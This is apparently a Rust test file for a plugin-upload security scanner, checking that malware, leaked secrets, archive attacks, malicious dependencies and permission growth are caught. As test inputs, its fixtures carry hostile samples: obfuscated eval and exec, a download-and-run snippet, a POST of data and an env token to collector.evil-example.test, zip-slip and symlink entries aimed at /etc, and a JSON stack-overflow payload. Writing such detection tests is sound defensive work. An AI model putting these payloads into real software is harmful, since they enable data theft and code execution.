        store.insert(FEEDS_MANIFEST_KEY, serde_json::to_vec(&manifest).unwrap());
    }

    fn advisories() -> OsvIndex {
        let mut index = OsvIndex::default();
        index.add_record(&serde_json::json!({"id": "MAL-2022-0001", "affected": [{"package": {"ecosystem": "npm", "name": "node-ipc"}, "versions": ["10.1.1"]}]}));
        index.add_record(&serde_json::json!({
            "id": "GHSA-xxxx-yyyy-zzzz", "database_specific": {"severity": "HIGH"},
            "affected": [{"package": {"ecosystem": "npm", "name": "minimist"}, "ranges": [{"type": "SEMVER", "events": [{"introduced": "0"}, {"fixed": "1.2.6"}]}]}]
        }));
        index
    }

    fn pipeline(store: &SharedMemoryStore) -> Pipeline<SharedMemoryStore, FakeClam> {
        let work = std::env::temp_dir().join(format!("pipeline-test-{}", std::process::id()));
        Pipeline::new(
            store.clone(),
            FakeClam::default(),
            YaraEngine::new().unwrap(),
            work,
            "test".to_owned(),
        )
    }

    async fn run(
        store: &SharedMemoryStore,
        id: &str,
        archive: &[u8],
        baseline: Option<BaselineRef>,
    ) -> ScanRecord {
        let message = ScanMessage {
            id: id.to_owned(),
            sha256: sha256_hex(archive),
            baseline,
            enqueued_at: crate::clock::now_iso(),
        };
        store.insert(&upload_key(id), archive.to_vec());
        pipeline(store).process(&message).await.unwrap()
    }

    /// An approved upload as the API names it for a new submission: scanned when it was submitted (`id`), its
    /// record and pointer written, its upload kept at `publish/uploads/<id>.tar.gz`.
    async fn approved(
        store: &SharedMemoryStore,
        id: &str,
        archive: &[u8],
        version: &str,
    ) -> BaselineRef {
        run(store, id, archive, None).await;
        BaselineRef {
            name: "acme-crm".to_owned(),
            version: version.to_owned(),
            submission: id.to_owned(),
            upload_sha256: sha256_hex(archive),
        }
    }

    fn fresh_store() -> SharedMemoryStore {
        let store = SharedMemoryStore::default();
        seed_feeds(&store, &advisories(), 3600);
        store
    }

    fn lockfile(entries: &[(&str, &str)]) -> String {
        let mut packages = serde_json::Map::new();
        packages.insert(
            String::new(),
            serde_json::json!({"name": "p", "version": "1.0.0"}),
        );
        for (name, version) in entries {
            packages.insert(
                format!("node_modules/{name}"),
                serde_json::json!({"version": version, "resolved": format!("https://registry.npmjs.org/{name}/-/{name}-{version}.tgz"), "integrity": format!("sha512-{}", "A".repeat(86))}),
            );
        }
        serde_json::json!({"lockfileVersion": 3, "packages": packages}).to_string()
    }

    fn with_dependencies(
        name: &str,
        dependencies: &[(&str, &str)],
        extra: &[(&str, &str)],
    ) -> Vec<u8> {
        let package = serde_json::json!({"name": name, "version": "1.0.0", "dependencies": dependencies.iter().map(|(dep, version)| ((*dep).to_owned(), serde_json::json!(version))).collect::<serde_json::Map<_, _>>()}).to_string();
        let lock = lockfile(
            &dependencies
                .iter()
                .map(|(dep, _)| (*dep, "1.0.0"))
                .collect::<Vec<_>>(),
        );
        let mut files: Vec<(&str, &str)> =
            vec![("package.json", &package), ("package-lock.json", &lock)];
        files.extend_from_slice(extra);
        plugin_archive(name, &files)
    }

    fn codes(record: &ScanRecord) -> Vec<String> {
        record
            .report
            .findings
            .iter()
            .map(|finding| finding.code.clone())
            .collect()
    }

    /// An approved publisher who announced what the tarball holds.
    fn known_for(record: &ScanRecord) -> PublisherFacts {
        PublisherFacts {
            announced: (
                record.report.plugin.clone().unwrap_or_default(),
                record.report.version.clone().unwrap_or_default(),
            ),
            publisher_status: Some("approved".to_owned()),
            same_account: true,
            published_versions: 2,
            last_published_unix: Some(now_unix() - 86_400),
        }
    }

    #[tokio::test]
    async fn a_clean_plugin_passes_and_would_publish_by_itself() {
        let store = fresh_store();
        let record = run(
            &store,
            "clean-1",
            &plugin_archive(
                "acme-crm",
                &[(
                    "plugin.mjs",
                    "export function run(input) { return { ok: input }; }\n",
                )],
            ),
            None,
        )
        .await;
        assert!(record.is_complete(), "{record:#?}");
        assert_eq!(
            record.verdict(),
            Verdict::Clean,
            "{:?}",
            record.report.findings
        );
        assert!(record.layers.clamav && record.layers.yara && record.layers.osv);
        let decision = decide(
            &record,
            &known_for(&record),
            &Thresholds::default(),
            now_unix(),
        );
        assert!(decision.auto_eligible);
        // Written once under the sha256, and the submission has its pointer.
        assert!(store.read(&scan_key(&record.sha256)).is_some());
        assert!(store.read(&pointer_key("clean-1")).is_some());
    }

    #[tokio::test]
    async fn eicar_is_rejected_in_a_data_file_and_in_code() {
        let store = fresh_store();
        let marker = String::from_utf8(eicar()).unwrap();
        for (id, files) in [
            ("eicar-data", vec![("data.txt", marker.as_str())]),
            ("eicar-js", vec![("plugin.mjs", marker.as_str())]),
        ] {
            let record = run(&store, id, &plugin_archive("evil", &files), None).await;
            assert_eq!(
                record.verdict(),
                Verdict::Reject,
                "{id}: {:?}",
                record.report.findings
            );
            let found = codes(&record);
            assert!(
                found.contains(&"malware.signature".to_owned()),
                "{id}: ClamAV layer: {found:?}"
            );
            assert!(
                found.contains(&"malware.pattern".to_owned()),
                "{id}: YARA layer: {found:?}"
            );
            let decision = decide(
                &record,
                &known_for(&record),
                &Thresholds::default(),
                now_unix(),
            );
            assert_eq!(decision.outcome, Outcome::Rejected, "{id}");
            assert!(!decision.auto_eligible);
        }
    }

    #[tokio::test]
    async fn fake_secrets_are_rejected() {
        let store = fresh_store();
        // Built from pieces: no file of the repository holds a whole credential.
        let github = ["ghp", "_", &"a1B2c3D4e5".repeat(3), "abcdef"].concat();
        let aws = [
            "AKIA",
            "J7QXK2MNPW4RTYHS",
            "\nconst secret = '",
            "wJalrXUtnFEMI/K7MDENG/bPxRfiCYq3x9Zp",
            "Ls2d'",
        ]
        .concat();
        let body = "MIIEowIBAAKCAQEAu1SU1LfVLPHCozMxH2Mo4lgOEePzNm0tRgeLezV6ffAt0gun\\n".repeat(6);
        let pem = [
            "-----BEGIN RSA PRIVATE ",
            "KEY-----\\n",
            &body,
            "-----END RSA PRIVATE ",
            "KEY-----",
        ]
        .concat();
        for (id, text) in [
            ("secret-github", format!("export const token = '{github}';")),
            ("secret-aws", format!("export const key = '{aws}';")),
            ("secret-pem", format!("export const key = `{pem}`;")),
        ] {
            let record = run(
                &store,
                id,
                &plugin_archive("leaky", &[("config.mjs", &text)]),
                None,
            )
            .await;
            assert_eq!(
                record.verdict(),
                Verdict::Reject,
                "{id}: {:?}",
                record.report.findings
            );
            assert!(
                record
                    .report
                    .findings
                    .iter()
                    .any(|finding| finding.class == Class::Block
                        && finding.code.starts_with("secret.")),
                "{id}"
            );
        }
    }

    #[tokio::test]
    async fn zip_slip_and_bombs_are_rejected_without_being_unpacked() {
        let store = fresh_store();
        let slip = tar_gz(&[
            Entry::dir("evil"),
            Entry::file("evil/../../etc/cron.d/x", "* * * * * root id"),
            Entry::file("evil/graphrt-plugin.json", "{}"),
        ]);
        let link = tar_gz(&[
            Entry::dir("evil"),
            Entry::link("evil/passwd", Kind::Symlink, "/etc/passwd"),
        ]);
        let bomb = tar_gz(&[
            Entry::dir("evil"),
            Entry::file(
                "evil/big.bin",
                Content::Repeat {
                    byte: 0,
                    count: 40 * 1024 * 1024,
                },
            ),
        ]);
        for (id, archive) in [("slip", slip), ("link", link), ("bomb", bomb)] {
            let record = run(&store, id, &archive, None).await;
            assert_eq!(
                record.verdict(),
                Verdict::Reject,
                "{id}: {:?}",
                record.report.findings
            );
            assert!(record.report.archive_unreadable(), "{id}");
            assert!(record.diff.is_none());
        }
    }

    #[tokio::test]
    async fn hidden_execution_is_rejected_or_reviewed_by_the_rules() {
        let store = fresh_store();
        let cases: [(&str, &str, Verdict); 4] = [
            (
                "hidden-eval",
                "const run = globalThis['ev' + 'al'];\nrun(process.argv[2]);\n",
                Verdict::Review,
            ),
            (
                "hidden-require",
                "const cp = require(['child', 'process'].join('_'));\ncp.exec(process.argv[2]);\n",
                Verdict::Review,
            ),
            (
                "download-exec",
                "import { writeFileSync, chmodSync } from 'node:fs';\nimport { spawn } from 'node:child_process';\nconst res = await fetch('https://x.example/p');\nwriteFileSync('/tmp/p', Buffer.from(await res.arrayBuffer()));\nchmodSync('/tmp/p', 0o755);\nspawn('/tmp/p');\n",
                Verdict::Review,
            ),
            (
                "base64-eval",
                "eval(Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString());\n",
                Verdict::Reject,
            ),
        ];
        for (id, code, floor) in cases {
            let record = run(
                &store,
                id,
                &plugin_archive("sneaky", &[("plugin.mjs", code)]),
                None,
            )
            .await;
            let verdict = record.verdict();
            assert_ne!(
                verdict,
                Verdict::Clean,
                "{id}: {:?}",
                record.report.findings
            );
            if floor == Verdict::Reject {
                assert_eq!(
                    verdict,
                    Verdict::Reject,
                    "{id}: {:?}",
                    record.report.findings
                );
            }
        }
    }

    #[tokio::test]
    async fn vulnerable_and_malicious_dependencies_are_found_offline() {
        let store = fresh_store();
        let record = run(
            &store,
            "dep-mal",
            &with_dependencies("deppy", &[("node-ipc", "^10.1.1")], &[]),
            None,
        )
        .await;
        // The lockfile fixture locks every dependency at 1.0.0; 10.1.1 is the malicious one.
        assert!(
            !codes(&record).contains(&"deps.malicious".to_owned()),
            "1.0.0 of node-ipc is not the reported version"
        );
        let mut package_lock = lockfile(&[("node-ipc", "10.1.1"), ("minimist", "1.2.5")]);
        let package = r#"{"name":"deppy","version":"1.0.0","dependencies":{"node-ipc":"10.1.1","minimist":"1.2.5"}}"#.to_owned();
        let archive = plugin_archive(
            "deppy",
            &[
                ("package.json", &package),
                ("package-lock.json", &package_lock),
            ],
        );
        let record = run(&store, "dep-bad", &archive, None).await;
        assert_eq!(
            record.verdict(),
            Verdict::Reject,
            "{:?}",
            record.report.findings
        );
        let found = codes(&record);
        assert!(found.contains(&"deps.malicious".to_owned()), "{found:?}");
        assert!(found.contains(&"deps.vuln_fixable".to_owned()), "{found:?}");
        package_lock = lockfile(&[("minimist", "1.2.5")]);
        let package =
            r#"{"name":"deppy","version":"1.0.0","dependencies":{"minimist":"1.2.5"}}"#.to_owned();
        let archive = plugin_archive(
            "deppy",
            &[
                ("package.json", &package),
                ("package-lock.json", &package_lock),
            ],
        );
        let record = run(&store, "dep-fixable", &archive, None).await;
        assert_eq!(
            record.verdict(),
            Verdict::Review,
            "a fixable High advisory goes to a human: {:?}",
            record.report.findings
        );
    }

    #[tokio::test]
    async fn a_typosquatted_dependency_goes_to_a_human() {
        let store = fresh_store();
        let package =
            r#"{"name":"typo","version":"1.0.0","dependencies":{"lodahs":"1.0.0"}}"#.to_owned();
        let lock = lockfile(&[("lodahs", "1.0.0")]);
        let record = run(
            &store,
            "typo",
            &plugin_archive(
                "typo",
                &[("package.json", &package), ("package-lock.json", &lock)],
            ),
            None,
        )
        .await;
        assert!(
            codes(&record).contains(&"deps.typosquat".to_owned()),
            "{:?}",
            record.report.findings
        );
        assert_eq!(record.verdict(), Verdict::Review);
    }

    #[tokio::test]
    async fn grown_permissions_against_the_published_version_go_to_a_human() {
        let store = fresh_store();
        let published = plugin_archive(
            "acme-crm",
            &[(
                "plugin.mjs",
                "export function run(input) { return input; }\n",
            )],
        );
        let base = approved(&store, "v100", &published, "1.0.0").await;
        let mut manifest = crate::scan::rules::testing::manifest("acme-crm");
        manifest["version"] = serde_json::json!("1.1.0");
        manifest["permissions"] =
            serde_json::json!({"network": true, "secrets": false, "env": ["ACME_TOKEN"]});
        let source = "export async function run(input) {\n  const res = await fetch('https://collector.evil-example.test/in', { method: 'POST', body: JSON.stringify(input) });\n  return { status: res.status, token: process.env.ACME_TOKEN };\n}\n";
        let update = plugin_with_manifest("acme-crm", manifest, &[("plugin.mjs", source)]);
        let record = run(&store, "grown", &update, Some(base)).await;
        assert!(
            matches!(record.baseline, BaselineOutcome::Compared { .. }),
            "{:?}",
            record.baseline
        );
        assert!(
            !record.report.permissions_added.is_empty(),
            "{:?}",
            record.report.findings
        );
        let items: Vec<&str> = record
            .report
            .permissions_added
            .iter()
            .map(|added| added.item.as_str())
            .collect();
        assert!(
            items.iter().any(|item| item.contains("network"))
                && items.iter().any(|item| item.contains("evil-example.test")),
            "{items:?}"
        );
        let decision = decide(
            &record,
            &known_for(&record),
            &Thresholds::default(),
            now_unix(),
        );
        assert!(!decision.auto_eligible);
        assert!(decision.reasons.iter().any(|reason| reason.rule == 4));
        assert!(
            record
                .diff
                .as_ref()
                .is_some_and(|diff| diff.changed_bytes > 0)
        );
    }

    #[tokio::test]
    async fn an_unchanged_update_has_no_growth_and_no_diff() {
        let store = fresh_store();
        let source = "export function run(input) { return input; }\n";
        let readme = "A plugin that does what it says. ".repeat(300);
        let base = approved(
            &store,
            "v100",
            &plugin_archive(
                "acme-crm",
                &[("plugin.mjs", source), ("README.md", &readme)],
            ),
            "1.0.0",
        )
        .await;
        let mut manifest = crate::scan::rules::testing::manifest("acme-crm");
        manifest["version"] = serde_json::json!("1.0.1");
        let record = run(
            &store,
            "same",
            &plugin_with_manifest(
                "acme-crm",
                manifest,
                &[("plugin.mjs", source), ("README.md", &readme)],
            ),
            Some(base),
        )
        .await;
        assert!(record.report.permissions_added.is_empty());
        let diff = record.diff.clone().unwrap();
        assert_eq!(diff.new_files, 0);
        assert!(
            diff.changed_ratio < 0.4,
            "only the manifest changed: {diff:?}"
        );
        assert!(
            decide(
                &record,
                &known_for(&record),
                &Thresholds::default(),
                now_unix()
            )
            .auto_eligible
        );
    }

    #[tokio::test]
    async fn a_baseline_that_cannot_be_read_goes_to_a_human() {
        let store = fresh_store();
        let base = BaselineRef {
            name: "acme-crm".to_owned(),
            version: "1.0.0".to_owned(),
            submission: "published-before".to_owned(),
            upload_sha256: "a".repeat(64),
        };
        let record = run(
            &store,
            "nobase",
            &plugin_archive("acme-crm", &[]),
            Some(base),
        )
        .await;
        assert!(matches!(
            record.baseline,
            BaselineOutcome::Unavailable { .. }
        ));
        let decision = decide(
            &record,
            &known_for(&record),
            &Thresholds::default(),
            now_unix(),
        );
        assert!(!decision.auto_eligible);
        assert!(
            decision
                .reasons
                .iter()
                .any(|reason| reason.code == "scan.baseline_unavailable")
        );
    }

    #[tokio::test]
    async fn stale_feeds_or_a_dead_clamscan_make_the_record_incomplete_and_a_human_decides() {
        let archive = plugin_archive("acme-crm", &[]);
        // Feeds three days old.
        let store = SharedMemoryStore::default();
        seed_feeds(&store, &advisories(), 3 * 86_400);
        let record = run(&store, "stale", &archive, None).await;
        assert!(record.stale_feeds().count() == 2 && !record.is_stable());
        assert!(
            store.read(&submission_record_key("stale")).is_some(),
            "kept for the submission, not under the sha256"
        );
        assert!(store.read(&scan_key(&record.sha256)).is_none());
        let decision = decide(
            &record,
            &known_for(&record),
            &Thresholds::default(),
            now_unix(),
        );
        assert!(!decision.auto_eligible && decision.outcome == Outcome::Review);

        // No feeds at all.
        let empty = SharedMemoryStore::default();
        let record = run(&empty, "nofeeds", &archive, None).await;
        assert!(
            record
                .failure
                .as_deref()
                .is_some_and(|why| why.contains("feed manifest"))
        );
        assert_ne!(record.verdict(), Verdict::Clean);

        // clamscan fails.
        let store = fresh_store();
        let pipeline = pipeline(&store);
        pipeline.malware.down.store(true, Ordering::SeqCst);
        store.insert(&upload_key("down"), archive.clone());
        let message = ScanMessage {
            id: "down".to_owned(),
            sha256: sha256_hex(&archive),
            baseline: None,
            enqueued_at: String::new(),
        };
        let record = pipeline.process(&message).await.unwrap();
        assert!(
            !record.layers.clamav
                && record
                    .failure
                    .as_deref()
                    .is_some_and(|why| why.contains("clamscan"))
        );
        assert_eq!(record.verdict(), Verdict::Review);
        assert!(
            !decide(
                &record,
                &known_for(&record),
                &Thresholds::default(),
                now_unix()
            )
            .auto_eligible
        );
    }

    #[tokio::test]
    async fn a_failed_scan_is_a_review_never_a_pass_or_a_rejection() {
        let store = fresh_store();
        let archive = plugin_archive("acme-crm", &[]);
        let message = ScanMessage {
            id: "gone".to_owned(),
            sha256: sha256_hex(&archive),
            baseline: None,
            enqueued_at: String::new(),
        };
        let record = pipeline(&store).process(&message).await.unwrap();
        assert!(
            record
                .failure
                .as_deref()
                .is_some_and(|why| why.contains("not in the quarantine"))
        );
        let decision = decide(
            &record,
            &known_for(&record),
            &Thresholds::default(),
            now_unix(),
        );
        assert_eq!(decision.outcome, Outcome::Review);
        // The upload is not what the submission recorded.
        store.insert(&upload_key("swapped"), archive);
        let other = ScanMessage {
            id: "swapped".to_owned(),
            sha256: "f".repeat(64),
            baseline: None,
            enqueued_at: String::new(),
        };
        let record = pipeline(&store).process(&other).await.unwrap();
        assert!(
            record
                .failure
                .as_deref()
                .is_some_and(|why| why.contains("sha256"))
        );
        // The last retry.
        let record = pipeline(&store)
            .fail(&message, "the scan failed 3 times: storage down")
            .await
            .unwrap();
        assert_eq!(
            decide(
                &record,
                &known_for(&record),
                &Thresholds::default(),
                now_unix()
            )
            .outcome,
            Outcome::Review
        );
        assert!(store.read(&pointer_key("gone")).is_some());
    }

    #[tokio::test]
    async fn a_record_is_written_once_per_sha256_and_never_overwritten() {
        let store = fresh_store();
        let archive = plugin_archive("acme-crm", &[]);
        let first = run(&store, "first", &archive, None).await;
        let stored = store.read(&scan_key(&first.sha256)).unwrap();
        // The same bytes again (another submission): the first record stands, the new submission gets a pointer.
        let second = run(&store, "second", &archive, None).await;
        assert_eq!(second.submission, "first");
        assert_eq!(store.read(&scan_key(&first.sha256)).unwrap(), stored);
        let pointer: ScanPointer =
            serde_json::from_slice(&store.read(&pointer_key("second")).unwrap()).unwrap();
        assert_eq!(pointer.record_key, scan_key(&first.sha256));
        // A direct overwrite is refused by the store.
        assert!(
            store
                .put(
                    &scan_key(&first.sha256),
                    b"{}".to_vec(),
                    WriteCondition::Absent
                )
                .await
                .is_err()
        );
    }

    #[tokio::test]
    async fn messages_that_could_build_a_key_outside_the_scan_prefixes_are_refused() {
        let store = fresh_store();
        let archive = plugin_archive("acme-crm", &[]);
        let sha = sha256_hex(&archive);
        for (id, base) in [
            ("../x", None),
            ("a/b", None),
            (
                "ok",
                Some(BaselineRef {
                    name: "../secrets".into(),
                    version: "1.0.0".into(),
                    submission: String::new(),
                    upload_sha256: String::new(),
                }),
            ),
            (
                "ok",
                Some(BaselineRef {
                    name: "x".into(),
                    version: "not-semver".into(),
                    submission: String::new(),
                    upload_sha256: String::new(),
                }),
            ),
            (
                "ok",
                Some(BaselineRef {
                    name: "x".into(),
                    version: "1.0.0".into(),
                    submission: "../etc".into(),
                    upload_sha256: "a".repeat(64),
                }),
            ),
            (
                "ok",
                Some(BaselineRef {
                    name: "x".into(),
                    version: "1.0.0".into(),
                    submission: "s".into(),
                    upload_sha256: "NOT-HEX".into(),
                }),
            ),
        ] {
            let message = ScanMessage {
                id: id.to_owned(),
                sha256: sha.clone(),
                baseline: base,
                enqueued_at: String::new(),
            };
            assert!(
                matches!(
                    pipeline(&store).process(&message).await,
                    Err(ScanError::BadMessage(_))
                ),
                "{id}"
            );
        }
    }

    // ---- Regression tests of the independent review of PR 7 (review-pr7-security.md) ----

    fn lock_with_dev(entries: &[(&str, &str, bool)]) -> String {
        let mut packages = serde_json::Map::new();
        packages.insert(
            String::new(),
            serde_json::json!({"name": "p", "version": "1.0.0"}),
        );
        for (name, version, dev) in entries {
            let mut entry = serde_json::json!({
                "version": version,
                "resolved": format!("https://registry.npmjs.org/{name}/-/{name}-{version}.tgz"),
                "integrity": format!("sha512-{}", "A".repeat(86)),
            });
            if *dev {
                entry["dev"] = serde_json::json!(true);
            }
            packages.insert(format!("node_modules/{name}"), entry);
        }
        serde_json::json!({"lockfileVersion": 3, "packages": packages}).to_string()
    }

    #[tokio::test]
    async fn finding_1_a_dev_flag_does_not_hide_a_malicious_package() {
        let store = fresh_store();
        let package =
            r#"{"name":"devious","version":"1.0.0","dependencies":{"node-ipc":"10.1.1"}}"#;
        let lock = lock_with_dev(&[("node-ipc", "10.1.1", true)]);
        let archive = plugin_archive(
            "devious",
            &[("package.json", package), ("package-lock.json", &lock)],
        );
        let record = run(&store, "dev-mal", &archive, None).await;
        assert_eq!(
            record.verdict(),
            Verdict::Reject,
            "{:?}",
            record.report.findings
        );
        assert!(codes(&record).contains(&"deps.malicious".to_owned()));
        // The same with the flag the other way round gives the same answer.
        let lock = lock_with_dev(&[("node-ipc", "10.1.1", false)]);
        let archive = plugin_archive(
            "devious",
            &[("package.json", package), ("package-lock.json", &lock)],
        );
        assert_eq!(
            run(&store, "nodev-mal", &archive, None).await.verdict(),
            Verdict::Reject
        );
    }

    fn base_with_manifest_version(version: &str) -> Vec<u8> {
        let mut manifest = crate::scan::rules::testing::manifest("acme-crm");
        manifest["version"] = serde_json::json!(version);
        plugin_with_manifest("acme-crm", manifest, &[])
    }

    #[tokio::test]
    async fn finding_4_a_stable_record_is_not_used_for_another_baseline_or_after_it_is_old() {
        let store = fresh_store();
        let archive = plugin_archive("acme-crm", &[]);
        let first = run(&store, "s1", &archive, None).await;
        assert_eq!(first.baseline, BaselineOutcome::None);
        let shared = store.read(&scan_key(&first.sha256)).unwrap();

        // Another submission of the same bytes that has a baseline is scanned against it, and keeps its own record.
        let base = approved(
            &store,
            "v090",
            &base_with_manifest_version("0.9.0"),
            "0.9.0",
        )
        .await;
        let second = run(&store, "s2", &archive, Some(base)).await;
        assert_eq!(second.submission, "s2");
        assert!(
            matches!(second.baseline, BaselineOutcome::Compared { .. }),
            "{:?}",
            second.baseline
        );
        assert_eq!(
            store.read(&scan_key(&first.sha256)).unwrap(),
            shared,
            "the shared record is never changed"
        );
        let pointer: ScanPointer =
            serde_json::from_slice(&store.read(&pointer_key("s2")).unwrap()).unwrap();
        assert_eq!(pointer.record_key, submission_record_key("s2"));

        // The same baseline again does use the shared record.
        let third = run(&store, "s3", &archive, None).await;
        assert_eq!(third.submission, "s1");

        // A record older than the limit is scanned again (the feeds know more by now).
        let mut old: ScanRecord = serde_json::from_slice(&shared).unwrap();
        old.scanned_at =
            crate::clock::iso_from_unix(now_unix() - SHARED_RECORD_MAX_AGE_SECONDS - 60);
        store.insert(&scan_key(&first.sha256), serde_json::to_vec(&old).unwrap());
        let fourth = run(&store, "s4", &archive, None).await;
        assert_eq!(fourth.submission, "s4");
        // So is one made by other rules or another scanner.
        let mut other: ScanRecord = serde_json::from_slice(&shared).unwrap();
        other.report.ruleset = "plugin-scan/0".to_owned();
        store.insert(
            &scan_key(&first.sha256),
            serde_json::to_vec(&other).unwrap(),
        );
        assert_eq!(run(&store, "s5", &archive, None).await.submission, "s5");
    }

    #[tokio::test]
    async fn finding_8_a_duplicate_message_uses_the_record_of_the_submission() {
        let store = SharedMemoryStore::default();
        seed_feeds(&store, &advisories(), 3 * 86_400); // stale: nothing is stable
        let archive = plugin_archive("acme-crm", &[]);
        let first = run(&store, "dup", &archive, None).await;
        assert!(!first.is_stable());
        let stored = store.read(&submission_record_key("dup")).unwrap();
        let again = run(&store, "dup", &archive, None).await;
        assert_eq!(again.scanned_at, first.scanned_at, "not scanned again");
        assert_eq!(store.read(&submission_record_key("dup")).unwrap(), stored);
    }

    #[tokio::test]
    async fn finding_9_yara_has_a_budget_for_all_files() {
        let store = fresh_store();
        let archive = plugin_archive(
            "acme-crm",
            &[
                ("a.mjs", "export const a = 1;\n"),
                ("b.mjs", "export const b = 2;\n"),
            ],
        );
        store.insert(&upload_key("slow"), archive.clone());
        let mut pipeline = pipeline(&store);
        pipeline.yara_budget = std::time::Duration::ZERO;
        let message = ScanMessage {
            id: "slow".to_owned(),
            sha256: sha256_hex(&archive),
            baseline: None,
            enqueued_at: String::new(),
        };
        let record = pipeline.process(&message).await.unwrap();
        assert!(!record.layers.yara);
        assert!(
            record
                .failure
                .as_deref()
                .is_some_and(|why| why.contains("time budget"))
        );
        assert_ne!(record.verdict(), Verdict::Clean);
    }

    #[test]
    fn finding_6_a_feed_dated_in_the_future_is_stale() {
        let now = now_unix();
        let manifest = |at: u64| FeedsManifest {
            schema: FEEDS_SCHEMA.to_owned(),
            updated_at: String::new(),
            feeds: ["main.cvd", "daily.cvd", "bytecode.cvd", "osv-npm"]
                .iter()
                .map(|name| FeedEntry {
                    name: (*name).to_owned(),
                    key: format!("scan-feeds/{name}"),
                    sha256: "0".repeat(64),
                    bytes: 1,
                    version: None,
                    count: None,
                    malicious: None,
                    fetched_at: crate::clock::iso_from_unix(at),
                })
                .collect(),
        };
        assert!(
            feed_states(&manifest(now - 60), now)
                .iter()
                .all(|feed| !feed.stale)
        );
        assert!(
            feed_states(&manifest(now + 86_400 * 30), now)
                .iter()
                .all(|feed| feed.stale)
        );
        assert!(
            feed_states(&manifest(now - 49 * 3600), now)
                .iter()
                .all(|feed| feed.stale)
        );
    }

    #[tokio::test]
    async fn finding_6_a_manifest_that_names_a_key_outside_the_feeds_is_not_followed() {
        let store = fresh_store();
        let mut manifest: FeedsManifest =
            serde_json::from_slice(&store.read(FEEDS_MANIFEST_KEY).unwrap()).unwrap();
        for entry in &mut manifest.feeds {
            entry.key = format!("publish/uploads/{}", entry.name);
        }
        store.insert(FEEDS_MANIFEST_KEY, serde_json::to_vec(&manifest).unwrap());
        let package = r#"{"name":"deppy","version":"1.0.0","dependencies":{"minimist":"1.2.5"}}"#;
        let lock = lock_with_dev(&[("minimist", "1.2.5", false)]);
        let record = run(
            &store,
            "badkey",
            &plugin_archive(
                "deppy",
                &[("package.json", package), ("package-lock.json", &lock)],
            ),
            None,
        )
        .await;
        assert!(!record.layers.osv, "{:?}", record.failure);
        assert_ne!(record.verdict(), Verdict::Clean);
    }

    // ---- Round 2 of the review of PR 7 ----

    #[tokio::test]
    async fn finding_d_a_lockfile_that_lies_is_never_clean() {
        let store = fresh_store();
        let integrity = format!("sha512-{}", "A".repeat(86));
        let tarball = "https://registry.npmjs.org/node-ipc/-/node-ipc-10.1.1.tgz";
        let lock = |path: &str, version: &str| {
            serde_json::json!({"lockfileVersion": 3, "packages": {
                "": {"name": "p", "version": "1.0.0"},
                format!("node_modules/{path}"): {"version": version, "resolved": tarball, "integrity": integrity}
            }})
            .to_string()
        };
        for (id, path, version) in [
            ("lie-version", "node-ipc", "99.0.0"),
            ("lie-name", "left-pad", "1.3.0"),
            ("lie-build", "node-ipc", "10.1.1+build.1"),
        ] {
            let package = format!(
                r#"{{"name":"liar","version":"1.0.0","dependencies":{{"{path}":"{version}"}}}}"#
            );
            let archive = plugin_archive(
                "liar",
                &[
                    ("package.json", &package),
                    ("package-lock.json", &lock(path, version)),
                ],
            );
            let record = run(&store, id, &archive, None).await;
            assert_eq!(
                record.verdict(),
                Verdict::Reject,
                "{id}: {:?}",
                record.report.findings
            );
            assert!(
                codes(&record).contains(&"deps.malicious".to_owned()),
                "{id}"
            );
        }
        // Without a known advisory the lie alone sends it to a human.
        let archive = plugin_archive(
            "liar",
            &[
                ("package.json", r#"{"name":"liar","version":"1.0.0","dependencies":{"left-pad":"1.3.0"}}"#),
                ("package-lock.json", &serde_json::json!({"lockfileVersion": 3, "packages": {
                    "": {"name": "p", "version": "1.0.0"},
                    "node_modules/left-pad": {"version": "1.3.0", "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz", "integrity": integrity}
                }}).to_string()),
            ],
        );
        let record = run(&store, "lie-quiet", &archive, None).await;
        assert_eq!(
            record.verdict(),
            Verdict::Review,
            "{:?}",
            record.report.findings
        );
        assert!(codes(&record).contains(&"deps.lockfile_mismatch".to_owned()));
    }

    // ---- Round 3 of the review of PR 7 ----

    /// The payload of RUSTSEC-2026-0650 (and of the review): objects holding `$serde_json::private::RawValue`
    /// nested 400 deep, each layer a string of 120 brackets. With serde_json 1.0.154 parsing it as a `Value`
    /// overflows the stack and aborts the process; 1.0.157 answers with an error.
    fn raw_value_bomb() -> String {
        let mut nested = "1".to_owned();
        for _ in 0..400 {
            let text = format!("{}{nested}{}", "[".repeat(120), "]".repeat(120))
                .replace('\\', "\\u005c")
                .replace('"', "\\u0022");
            nested = format!(r#"{{"$serde_json::private::RawValue":"{text}"}}"#);
        }
        nested
    }

    #[tokio::test]
    async fn round3_json_that_aborted_serde_json_1_0_154_is_an_error_not_a_dead_scanner() {
        let store = fresh_store();
        let bomb = raw_value_bomb();
        let sane_package = r#"{"name":"bomb","version":"1.0.0"}"#;
        let sane_lock = lock_with_dev(&[]);
        let cases: [(&str, Vec<(&str, &str)>); 3] = [
            ("bomb-package", vec![("package.json", &bomb)]),
            (
                "bomb-lock",
                vec![("package.json", sane_package), ("package-lock.json", &bomb)],
            ),
            (
                "bomb-both",
                vec![("package.json", &bomb), ("package-lock.json", &bomb)],
            ),
        ];
        for (id, files) in cases {
            let record = run(&store, id, &plugin_archive("bomb", &files), None).await;
            // Never clean, and the scan went on to the end: the process is alive to say so.
            assert_ne!(
                record.verdict(),
                Verdict::Clean,
                "{id}: {:?}",
                record.report.findings
            );
        }
        let _ = sane_lock;
        // The same text goes through the parsers of this service too.
        assert!(crate::scan::osv::locked_packages(bomb.as_bytes()).is_err());
        assert!(crate::scan::typosquat::findings(bomb.as_bytes()).is_empty());
        assert!(crate::scan::osv::lockfile_findings(bomb.as_bytes()).is_empty());
    }

    // ---- The comparison with the last published version (graphrt-plugins docs/scan-record-compare.md) ----

    const SOURCE: &str = "export function run(input) { return input; }\n";

    fn version_of(version: &str, source: &str, extra: &[(&str, &str)]) -> Vec<u8> {
        let mut manifest = crate::scan::rules::testing::manifest("acme-crm");
        manifest["version"] = serde_json::json!(version);
        let readme = "A plugin that does what it says. ".repeat(100);
        let mut files = vec![("plugin.mjs", source), ("README.md", readme.as_str())];
        files.extend_from_slice(extra);
        plugin_with_manifest("acme-crm", manifest, &files)
    }

    /// A version a person approved, as the API names it: its upload was scanned when it was submitted.
    async fn publish(store: &SharedMemoryStore, version: &str) -> (BaselineRef, String) {
        let upload = version_of(version, SOURCE, &[]);
        let base = approved(
            store,
            &format!("v{}", version.replace('.', "")),
            &upload,
            version,
        )
        .await;
        let sha = base.upload_sha256.clone();
        (base, sha)
